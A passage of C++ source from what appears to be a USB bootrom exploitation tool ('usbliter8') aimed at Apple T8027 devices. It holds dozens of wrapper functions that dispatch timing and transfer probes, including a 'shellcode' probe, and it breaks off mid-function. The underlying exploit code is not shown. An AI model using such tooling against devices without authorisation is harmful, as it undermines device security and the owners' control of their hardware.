int usbliter8RunT8027FullLowerCoordinateSuspendSavedEdgePreserveProbe(
        UsbLiter8Device &device, uint32_t reset_recovery_us,
        uint32_t lockref_sof_phase_us, uint32_t suspend_idle_target_us,
        uint32_t idle_to_context_delay_us,
        bool target_depth_one) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_full_run_lower_coordinate_suspend_saved_edge_preserve_probe(
        reset_recovery_us, lockref_sof_phase_us, suspend_idle_target_us,
        idle_to_context_delay_us, target_depth_one);
}

int usbliter8RunT8027FullLowerCoordinateSuspendGapEdgePreserveProbe(
        UsbLiter8Device &device, uint32_t reset_recovery_us,
        uint32_t lockref_sof_phase_us, uint32_t suspend_idle_target_us,
        uint32_t gap_to_context_delay_us,
        bool target_depth_one) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_full_run_lower_coordinate_suspend_gap_edge_preserve_probe(
        reset_recovery_us, lockref_sof_phase_us, suspend_idle_target_us,
        gap_to_context_delay_us, target_depth_one);
}

int usbliter8RunT8027FullLowerCoordinateSuspendSemanticGapEdgePreserveProbe(
        UsbLiter8Device &device, uint32_t reset_recovery_us,
        uint32_t lockref_sof_phase_us, uint32_t suspend_idle_target_us,
        uint32_t gap_to_context_delay_us,
        bool target_depth_one) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_full_run_lower_coordinate_suspend_semantic_gap_edge_preserve_probe(
        reset_recovery_us, lockref_sof_phase_us, suspend_idle_target_us,
        gap_to_context_delay_us, target_depth_one);
}

int usbliter8RunT8027FullLowerCoordinateTranslationStartAbortPreserveProbe(
        UsbLiter8Device &device, uint32_t reset_recovery_us,
        uint32_t lockref_sof_phase_us, uint32_t precontext_delay_us,
        bool target_depth_one) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_full_run_lower_coordinate_translation_start_abort_preserve_probe(
        reset_recovery_us, lockref_sof_phase_us, precontext_delay_us,
        target_depth_one);
}

int usbliter8RunT8027FullLowerCoordinateTranslationStartAbortPostcontextProbe(
        UsbLiter8Device &device, uint32_t reset_recovery_us,
        uint32_t lockref_sof_phase_us, uint32_t postcontext_delay_us,
        bool target_depth_one) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_full_run_lower_coordinate_translation_start_abort_postcontext_probe(
        reset_recovery_us, lockref_sof_phase_us, postcontext_delay_us,
        target_depth_one);
}

int usbliter8RunT8027FullLowerCoordinateTranslationEdgeAbortPreserveProbe(
        UsbLiter8Device &device, uint32_t reset_recovery_us,
        uint32_t lockref_sof_phase_us, uint32_t precontext_delay_us,
        bool target_depth_one) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_full_run_lower_coordinate_translation_edge_abort_preserve_probe(
        reset_recovery_us, lockref_sof_phase_us, precontext_delay_us,
        target_depth_one);
}

int usbliter8RunT8027FullLowerCoordinateTranslationEdgeControlPreserveProbe(
        UsbLiter8Device &device, uint32_t reset_recovery_us,
        uint32_t lockref_sof_phase_us, uint32_t precontext_delay_us,
        bool target_depth_one) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_full_run_lower_coordinate_translation_edge_control_preserve_probe(
        reset_recovery_us, lockref_sof_phase_us, precontext_delay_us,
        target_depth_one);
}

int usbliter8RunT8027FullLowerCoordinateTranslationEdgeControlOneExitProbe(
        UsbLiter8Device &device, uint32_t reset_recovery_us,
        uint32_t lockref_sof_phase_us, uint32_t precontext_delay_us,
        bool target_depth_zero) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_full_run_lower_coordinate_translation_edge_control_one_exit_probe(
        reset_recovery_us, lockref_sof_phase_us, precontext_delay_us,
        target_depth_zero);
}

int usbliter8RunT8027FullLowerCoordinateTranslationEdgeControlOriginalProbe(
        UsbLiter8Device &device, uint32_t reset_recovery_us,
        uint32_t lockref_sof_phase_us, uint32_t precontext_delay_us,
        bool target_depth_one) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_full_run_lower_coordinate_translation_edge_control_original_probe(
        reset_recovery_us, lockref_sof_phase_us, precontext_delay_us,
        target_depth_one);
}

int usbliter8RunT8027FullLowerCoordinateContextRepairGetstateProbe(
        UsbLiter8Device &device, uint32_t reset_recovery_us,
        uint32_t lockref_sof_phase_us, uint32_t precontext_delay_us,
        uint32_t repair_delay_us, bool target_depth_one) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_full_run_lower_coordinate_context_repair_getstate_probe(
        reset_recovery_us, lockref_sof_phase_us, precontext_delay_us,
        repair_delay_us, target_depth_one);
}

int usbliter8RunT8027FullLowerCoordinateContextPreserveDepthProbe(
        UsbLiter8Device &device, uint32_t reset_recovery_us,
        uint32_t lockref_sof_phase_us, uint32_t predepth_settle_us,
        uint32_t critical_depth) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_full_run_lower_coordinate_context_preserve_depth_probe(
        reset_recovery_us, lockref_sof_phase_us, predepth_settle_us,
        critical_depth);
}

int usbliter8RunT8027FullLowerCoordinateContextPreserveRawProbe(
        UsbLiter8Device &device, uint32_t reset_recovery_us,
        uint32_t lockref_sof_phase_us, uint32_t predepth_settle_us,
        uint32_t critical_depth) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_full_run_lower_coordinate_context_preserve_raw_probe(
        reset_recovery_us, lockref_sof_phase_us, predepth_settle_us,
        critical_depth);
}

int usbliter8RunT8027FullLowerCoordinateContextPreserveDepthOnlyProbe(
        UsbLiter8Device &device, uint32_t reset_recovery_us,
        uint32_t lockref_sof_phase_us, uint32_t predepth_settle_us,
        uint32_t critical_depth) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_full_run_lower_coordinate_context_preserve_depth_only_probe(
        reset_recovery_us, lockref_sof_phase_us, predepth_settle_us,
        critical_depth);
}

int usbliter8RunT8027FullLowerCoordinateContextPreserveResetProbe(
        UsbLiter8Device &device, uint32_t reset_recovery_us,
        uint32_t lockref_sof_phase_us, uint32_t predepth_settle_us,
        uint32_t critical_depth) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_full_run_lower_coordinate_context_preserve_reset_probe(
        reset_recovery_us, lockref_sof_phase_us, predepth_settle_us,
        critical_depth);
}

int usbliter8RunT8027FullLowerCoordinateContextPreserveCompressedProbe(
        UsbLiter8Device &device, uint32_t reset_recovery_us,
        uint32_t lockref_sof_phase_us, uint32_t predepth_settle_us,
        uint32_t critical_depth) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_full_run_lower_coordinate_context_preserve_compressed_probe(
        reset_recovery_us, lockref_sof_phase_us, predepth_settle_us,
        critical_depth);
}

int usbliter8RunT8027FullLowerCoordinateContextPreserveCompressedResetProbe(
        UsbLiter8Device &device, uint32_t reset_recovery_us,
        uint32_t lockref_sof_phase_us, uint32_t predepth_settle_us,
        uint32_t critical_depth) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return
        t8027_full_run_lower_coordinate_context_preserve_compressed_reset_probe(
            reset_recovery_us, lockref_sof_phase_us, predepth_settle_us,
            critical_depth);
}

int usbliter8RunT8027FullLowerCoordinateOriginalContextCompressedResetProbe(
        UsbLiter8Device &device, uint32_t reset_recovery_us,
        uint32_t lockref_sof_phase_us, uint32_t precontext_delay_us,
        uint32_t critical_depth) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return
        t8027_full_run_lower_coordinate_original_context_compressed_reset_probe(
            reset_recovery_us, lockref_sof_phase_us, precontext_delay_us,
            critical_depth);
}

int usbliter8RunT8027FullLowerCoordinateOriginalSingleAbortCompressedResetProbe(
        UsbLiter8Device &device, uint32_t reset_recovery_us,
        uint32_t lockref_sof_phase_us, uint32_t critical_depth) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return
        t8027_full_run_lower_coordinate_original_single_abort_compressed_reset_probe(
            reset_recovery_us, lockref_sof_phase_us, critical_depth);
}

int usbliter8RunT8027FullLowerCoordinateOriginalDirectLowerCompressedResetProbe(
        UsbLiter8Device &device, uint32_t reset_recovery_us,
        uint32_t lockref_sof_phase_us, uint32_t critical_depth) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return
        t8027_full_run_lower_coordinate_original_direct_lower_compressed_reset_probe(
            reset_recovery_us, lockref_sof_phase_us, critical_depth);
}

int usbliter8RunT8027FullLowerCoordinateOriginalDirectLowerBoundedContinueProbe(
        UsbLiter8Device &device, uint32_t reset_recovery_us,
        uint32_t lockref_sof_phase_us, uint32_t critical_depth) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return
        t8027_full_run_lower_coordinate_original_direct_lower_bounded_continue_probe(
            reset_recovery_us, lockref_sof_phase_us, critical_depth);
}

int usbliter8RunT8027FullLowerCoordinateOriginalTransactionSplitBoundedProbe(
        UsbLiter8Device &device, uint32_t reset_recovery_us,
        uint32_t lockref_sof_phase_us, uint32_t critical_depth) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return
        t8027_full_run_lower_coordinate_original_transaction_split_bounded_probe(
            reset_recovery_us, lockref_sof_phase_us, critical_depth);
}

int usbliter8RunT8027FullLowerCoordinateOriginalTransactionRearmBoundedProbe(
        UsbLiter8Device &device, uint32_t reset_recovery_us,
        uint32_t lockref_sof_phase_us, uint32_t rearm_gap_us,
        uint32_t critical_depth) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return
        t8027_full_run_lower_coordinate_original_transaction_rearm_bounded_probe(
            reset_recovery_us, lockref_sof_phase_us, rearm_gap_us,
            critical_depth);
}

int usbliter8RunT8027FullLowerCoordinateOriginalTransactionInFillerBoundedProbe(
        UsbLiter8Device &device, uint32_t reset_recovery_us,
        uint32_t lockref_sof_phase_us, uint32_t leading_zlp_setups,
        bool accept_stall, uint32_t critical_depth) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return
        t8027_full_run_lower_coordinate_original_transaction_in_filler_bounded_probe(
            reset_recovery_us, lockref_sof_phase_us, leading_zlp_setups,
            accept_stall, critical_depth);
}

int usbliter8RunT8027FullLowerCoordinateOriginalTransactionInFillerBoundedStatusEdgeProbe(
        UsbLiter8Device &device, uint32_t reset_recovery_us,
        uint32_t lockref_sof_phase_us, uint32_t leading_zlp_setups,
        bool accept_stall, uint32_t critical_depth) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return
        t8027_full_run_lower_coordinate_original_transaction_in_filler_bounded_status_edge_probe(
            reset_recovery_us, lockref_sof_phase_us, leading_zlp_setups,
            accept_stall, critical_depth);
}

int usbliter8RunT8027FullLowerCoordinateOriginalTransactionInFillerLongProbe(
        UsbLiter8Device &device, uint32_t reset_recovery_us,
        uint32_t lockref_sof_phase_us, uint32_t leading_zlp_setups,
        bool accept_stall, uint32_t critical_depth) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return
        t8027_full_run_lower_coordinate_original_transaction_in_filler_long_probe(
            reset_recovery_us, lockref_sof_phase_us, leading_zlp_setups,
            accept_stall, critical_depth);
}

int usbliter8RunT8027OriginalDartNativeRebootLifecycleProbe(
        UsbLiter8Device &device, uint32_t critical_depth) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_full_run_original_dart_native_reboot_lifecycle_probe(
        critical_depth);
}

int usbliter8RunT8027OriginalDartNativeRebootResetLifecycleProbe(
        UsbLiter8Device &device, uint32_t critical_depth) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_full_run_original_dart_native_reboot_reset_lifecycle_probe(
        critical_depth);
}

int usbliter8RunT8027OriginalDartNativeRebootUpperLifecycleProbe(
        UsbLiter8Device &device, uint32_t critical_depth) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_full_run_original_dart_native_reboot_upper_lifecycle_probe(
        critical_depth);
}

int usbliter8RunT8027OriginalDartPoststreamIdleLifecycleProbe(
        UsbLiter8Device &device, uint32_t critical_depth) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_full_run_original_dart_poststream_idle_lifecycle_probe(
        critical_depth);
}

int usbliter8RunT8027OriginalDartPoststreamIdleUpperLifecycleProbe(
        UsbLiter8Device &device, uint32_t critical_depth) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_full_run_original_dart_poststream_idle_upper_lifecycle_probe(
        critical_depth);
}

int usbliter8RunT8027FullLowerCoordinateOriginalTransactionInFillerFullProbe(
        UsbLiter8Device &device, uint32_t reset_recovery_us,
        uint32_t lockref_sof_phase_us, uint32_t leading_zlp_setups,
        bool accept_stall, uint32_t critical_depth) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return
        t8027_full_run_lower_coordinate_original_transaction_in_filler_full_probe(
            reset_recovery_us, lockref_sof_phase_us, leading_zlp_setups,
            accept_stall, critical_depth);
}

int usbliter8RunT8027FullLowerCoordinateOriginalTransactionInFillerFullPanicProbe(
        UsbLiter8Device &device, uint32_t reset_recovery_us,
        uint32_t lockref_sof_phase_us, uint32_t leading_zlp_setups,
        bool accept_stall, uint32_t critical_depth) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return
        t8027_full_run_lower_coordinate_original_transaction_in_filler_full_panic_probe(
            reset_recovery_us, lockref_sof_phase_us, leading_zlp_setups,
            accept_stall, critical_depth);
}

int usbliter8RunT8027FullLowerCoordinateOriginalTransactionInFillerFullDirectPanicProbe(
        UsbLiter8Device &device, uint32_t reset_recovery_us,
        uint32_t lockref_sof_phase_us, uint32_t leading_zlp_setups,
        bool accept_stall, uint32_t critical_depth) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return
        t8027_full_run_lower_coordinate_original_transaction_in_filler_full_direct_panic_probe(
            reset_recovery_us, lockref_sof_phase_us, leading_zlp_setups,
            accept_stall, critical_depth);
}

int usbliter8RunT8027FullLowerCoordinateOriginalTransactionInFillerFullPassiveProbe(
        UsbLiter8Device &device, uint32_t reset_recovery_us,
        uint32_t lockref_sof_phase_us, uint32_t leading_zlp_setups,
        bool accept_stall, uint32_t critical_depth, bool return_control,
        uint32_t post_fcall_quiet_us, bool physical_reset_trigger,
        bool dctl_store_target, bool skip_post_bss_reset,
        uint32_t fcall_second_setup_size, int32_t bss_delta) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return
        t8027_full_run_lower_coordinate_original_transaction_in_filler_full_passive_probe(
            reset_recovery_us, lockref_sof_phase_us, leading_zlp_setups,
            accept_stall, critical_depth, return_control,
            post_fcall_quiet_us, physical_reset_trigger,
            dctl_store_target, skip_post_bss_reset,
            fcall_second_setup_size, bss_delta);
}

int usbliter8RunT8027FullLowerCoordinateOriginalTransactionInFillerFullDartControlPassiveProbe(
        UsbLiter8Device &device, bool return_control) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return
        t8027_full_run_lower_coordinate_original_transaction_in_filler_full_dart_control_passive_probe(
            return_control);
}

int usbliter8RunT8027FullLowerCoordinateOriginalTransactionInFillerFullDartStatusEdgePassiveProbe(
        UsbLiter8Device &device, bool return_control) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return
        t8027_full_run_lower_coordinate_original_transaction_in_filler_full_dart_status_edge_passive_probe(
            return_control);
}

int usbliter8RunT8027FullLowerCoordinateOriginalTransactionInFillerFullDartStatusEdgeDepth2PassiveProbe(
        UsbLiter8Device &device, bool return_control) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return
        t8027_full_run_lower_coordinate_original_transaction_in_filler_full_dart_status_edge_depth2_passive_probe(
            return_control);
}

int usbliter8RunT8027FullLowerCoordinateOriginalTransactionInFillerFullDartStatusEdgeDepth2DelayPassiveProbe(
        UsbLiter8Device &device, uint32_t status_edge_delay_us,
        bool return_control) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return
        t8027_full_run_lower_coordinate_original_transaction_in_filler_full_dart_status_edge_depth2_delay_passive_probe(
            status_edge_delay_us, return_control);
}

int usbliter8RunT8027FullLowerCoordinateOriginalTransactionInFillerFullDartStatusEdgeDepth2OwnerZeroPassiveProbe(
        UsbLiter8Device &device, bool return_control) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return
        t8027_full_run_lower_coordinate_original_transaction_in_filler_full_dart_status_edge_depth2_owner_zero_passive_probe(
            return_control);
}

int usbliter8RunT8027FullLowerCoordinateOriginalTransactionInFillerFullDartStatusEdgeDepth2OwnerZeroUpstreamPassiveProbe(
        UsbLiter8Device &device, bool return_control) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return
        t8027_full_run_lower_coordinate_original_transaction_in_filler_full_dart_status_edge_depth2_owner_zero_upstream_passive_probe(
            return_control);
}

int usbliter8RunT8027FullLowerCoordinateOriginalTransactionInFillerFullDartStatusEdgeDepth2OwnerZeroUpstreamSuspendPassiveProbe(
        UsbLiter8Device &device, bool return_control) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return
        t8027_full_run_lower_coordinate_original_transaction_in_filler_full_dart_status_edge_depth2_owner_zero_upstream_suspend_passive_probe(
            return_control);
}

int usbliter8RunT8027FullLowerCoordinateOriginalTransactionInFillerFullDartFreshDispatchPassiveProbe(
        UsbLiter8Device &device, bool return_control) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return
        t8027_full_run_lower_coordinate_original_transaction_in_filler_full_dart_fresh_dispatch_passive_probe(
            return_control);
}

int usbliter8RunT8027FullLowerCoordinateOriginalTransactionInFillerFullDartFreshDispatchDepth1PassiveProbe(
        UsbLiter8Device &device, bool return_control) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return
        t8027_full_run_lower_coordinate_original_transaction_in_filler_full_dart_fresh_dispatch_depth1_passive_probe(
            return_control);
}

int usbliter8RunT8027FullLowerCoordinateOriginalTransactionInFillerFullDartFreshDispatchDepth1PhasePassiveProbe(
        UsbLiter8Device &device, uint32_t lockref_sof_phase_us,
        bool return_control) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return
        t8027_full_run_lower_coordinate_original_transaction_in_filler_full_dart_fresh_dispatch_depth1_phase_passive_probe(
            lockref_sof_phase_us, return_control);
}

int usbliter8RunT8027FullLowerCoordinateOriginalTransactionInFillerFullDartFreshDispatchResetPassiveProbe(
        UsbLiter8Device &device, bool return_control) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return
        t8027_full_run_lower_coordinate_original_transaction_in_filler_full_dart_fresh_dispatch_reset_passive_probe(
            return_control);
}

int usbliter8RunT8027FullLowerCoordinateOriginalTransactionInFillerFullDartReturningPulseProbe(
        UsbLiter8Device &device, bool return_control) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return
        t8027_full_run_lower_coordinate_original_transaction_in_filler_full_dart_returning_pulse_probe(
            return_control);
}

int usbliter8RunT8027FullLowerCoordinateOriginalTransactionInFillerFullDartReturningPulseNoResetProbe(
        UsbLiter8Device &device, bool return_control) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return
        t8027_full_run_lower_coordinate_original_transaction_in_filler_full_dart_returning_pulse_no_reset_probe(
            return_control);
}

int usbliter8RunT8027FullLowerCoordinateOriginalTransactionInFillerFullDartReturningPulseCursorRecoverProbe(
        UsbLiter8Device &device, bool return_control) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return
        t8027_full_run_lower_coordinate_original_transaction_in_filler_full_dart_returning_pulse_cursor_recover_probe(
            return_control);
}

int usbliter8RunT8027FullLowerCoordinateOriginalTransactionInFillerFullResetOnlyReturningPulseProbe(
        UsbLiter8Device &device, bool return_control) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return
        t8027_full_run_lower_coordinate_original_transaction_in_filler_full_reset_only_returning_pulse_probe(
            return_control);
}

int usbliter8RunT8027FullLowerCoordinateOriginalTransactionInFillerFullResetOnlyReturningPulseNoPostBssResetProbe(
        UsbLiter8Device &device, bool return_control) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return
        t8027_full_run_lower_coordinate_original_transaction_in_filler_full_reset_only_returning_pulse_no_post_bss_reset_probe(
            return_control);
}

int usbliter8RunT8027FullLowerCoordinateOriginalTransactionInFillerFullResetOnlyMaterializedRearmPulseProbe(
        UsbLiter8Device &device, bool return_control) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return
        t8027_full_run_lower_coordinate_original_transaction_in_filler_full_reset_only_materialized_rearm_pulse_probe(
            return_control);
}

int usbliter8RunT8027FullLowerCoordinateOriginalTransactionInFillerFullCoordinateFixedRearmPulseProbe(
        UsbLiter8Device &device, bool return_control) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return
        t8027_full_run_lower_coordinate_original_transaction_in_filler_full_coordinate_fixed_rearm_pulse_probe(
            return_control);
}

int usbliter8RunT8027FullLowerCoordinateOriginalTransactionInFillerFullCoordinateFixedRearmPulseNoPostLongResetProbe(
        UsbLiter8Device &device, bool return_control) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return
        t8027_full_run_lower_coordinate_original_transaction_in_filler_full_coordinate_fixed_rearm_pulse_no_post_long_reset_probe(
            return_control);
}

int usbliter8RunT8027FullLowerCoordinateOriginalTransactionInFillerFullCoordinateFixedRearmPulseNoResetsProbe(
        UsbLiter8Device &device, bool return_control) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return
        t8027_full_run_lower_coordinate_original_transaction_in_filler_full_coordinate_fixed_rearm_pulse_no_resets_probe(
            return_control);
}

int usbliter8RunT8027FullLowerCoordinateOriginalTransactionInFillerFullCoordinateFixedRearmPulseNoResetsDualStackHoleProbe(
        UsbLiter8Device &device, bool return_control) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return
        t8027_full_run_lower_coordinate_original_transaction_in_filler_full_coordinate_fixed_rearm_pulse_no_resets_dual_stack_hole_probe(
            return_control);
}

int usbliter8RunT8027FullLowerCoordinateOriginalTransactionInFillerFullCoordinateFixedRearmPulseNoResetsDualStackHole6000Probe(
        UsbLiter8Device &device, bool return_control) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return
        t8027_full_run_lower_coordinate_original_transaction_in_filler_full_coordinate_fixed_rearm_pulse_no_resets_dual_stack_hole_6000_probe(
            return_control);
}

int usbliter8RunT8027FullLowerCoordinateOriginalTransactionInFillerFullCoordinateFixedRearmPulseNoResetsDualStackHole6000InWarmupProbe(
        UsbLiter8Device &device, bool return_control) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return
        t8027_full_run_lower_coordinate_original_transaction_in_filler_full_coordinate_fixed_rearm_pulse_no_resets_dual_stack_hole_6000_in_warmup_probe(
            return_control);
}

int usbliter8RunT8027FullLowerCoordinateOriginalTransactionInFillerFullCoordinateFixedRearmPulseNoResetsDualStackHole6000InWarmupDepth2Probe(
        UsbLiter8Device &device, bool return_control) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return
        t8027_full_run_lower_coordinate_original_transaction_in_filler_full_coordinate_fixed_rearm_pulse_no_resets_dual_stack_hole_6000_in_warmup_depth2_probe(
            return_control);
}

int usbliter8RunT8027FullUpperCoordinateOriginalTransactionInFillerFullCoordinateFixedRearmPulseNoResetsDualStackHole6000InWarmupDepth2Probe(
        UsbLiter8Device &device, bool return_control) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return
        t8027_full_run_upper_coordinate_original_transaction_in_filler_full_coordinate_fixed_rearm_pulse_no_resets_dual_stack_hole_6000_in_warmup_depth2_probe(
            return_control);
}

int usbliter8RunT8027FullUpperCoordinateOriginalTransactionInFillerFullCoordinateFixedRearmPulseNoResetsDualStackHole6000InWarmupDepth1Probe(
        UsbLiter8Device &device, bool return_control) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return
        t8027_full_run_upper_coordinate_original_transaction_in_filler_full_coordinate_fixed_rearm_pulse_no_resets_dual_stack_hole_6000_in_warmup_depth1_probe(
            return_control);
}

int usbliter8RunT8027PostFcallFreshTimerPositiveOracleProbe(
        UsbLiter8Device &device, bool return_control) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_full_run_post_fcall_fresh_timer_positive_oracle_probe(
        return_control);
}

int usbliter8RunT8027DartAicBridgePositiveOracleProbe(
        UsbLiter8Device &device, bool return_control) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_full_run_dart_aic_bridge_positive_oracle_probe(
        return_control);
}

int usbliter8RunT8027DartAicPrePcUnmaskOracleProbe(
        UsbLiter8Device &device, bool return_control) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_full_run_dart_aic_prepc_unmask_oracle_probe(
        return_control);
}

int usbliter8RunT8027DartUnit7DirectShellcodeProbe(
        UsbLiter8Device &device, bool return_control) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_dart_unit7_direct_shellcode_probe(return_control);
}

int usbliter8RunT8027DartUnit7FullAbortTargetProbe(
        UsbLiter8Device &device) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_dart_unit7_full_abort_target_probe();
}

int usbliter8RunT8027DartUnit7CleanupReconnectFullAbortProbe(
        UsbLiter8Device &device, bool return_control) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_dart_unit7_cleanup_reconnect_full_abort_probe(
        return_control);
}

int usbliter8RunT8027Ops3AbortConsumerProbe(UsbLiter8Device &device) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_ops3_abort_consumer_probe();
}

int usbliter8RunT8027Ops3Wd1ConsumerProbe(
        UsbLiter8Device &device, bool control) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_ops3_wd1_consumer_probe(control);
}

int usbliter8RunT8027Ops3Wd1StateConsumerProbe(
        UsbLiter8Device &device, bool control) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_ops3_wd1_state_consumer_probe(control);
}

int usbliter8RunT8027Ops3Wd1SettledConsumerProbe(
        UsbLiter8Device &device, bool control) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_ops3_wd1_settled_consumer_probe(control);
}

int usbliter8RunT8027Ops3Wd1RestoreConsumerProbe(
        UsbLiter8Device &device, bool control) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_ops3_wd1_restore_consumer_probe(control);
}

int usbliter8RunT8027Ops3Wd1RecoveredConsumerProbe(
        UsbLiter8Device &device, bool control) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_ops3_wd1_recovered_consumer_probe(control);
}

int usbliter8RunT8027Ops3DefaultLifecycleProbe(
        UsbLiter8Device &device) {
    (void)device;
    return -7;
}

bool usbliter8T8027Ops3PostbssResetRearmAbortReleased() {
    return t8027_ops3_postbss_reset_rearm_abort_released();
}

int usbliter8RunT8027Ops3PostbssResetRearmAbort(
        UsbLiter8Device &device) {
    if (!usbliter8T8027Ops3PostbssResetRearmAbortReleased()) return -7;
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_ops3_postbss_reset_rearm_abort_probe();
}

bool usbliter8T8027Ops3PrebssStandardStatusReleased() {
    return t8027_ops3_prebss_standard_status_released();
}

int usbliter8RunT8027Ops3PrebssStandardStatus(UsbLiter8Device &device) {
    if (!usbliter8T8027Ops3PrebssStandardStatusReleased()) return -7;
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_ops3_prebss_standard_status_probe();
}

bool usbliter8T8027Ops3PostlongStandardStatusReleased() {
    return t8027_ops3_postlong_standard_status_released();
}

int usbliter8RunT8027Ops3PostlongStandardStatus(UsbLiter8Device &device) {
    if (!usbliter8T8027Ops3PostlongStandardStatusReleased()) return -7;
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_ops3_postlong_standard_status_probe();
}

bool usbliter8T8027Ops3PostlongResetStandardStatusReleased() {
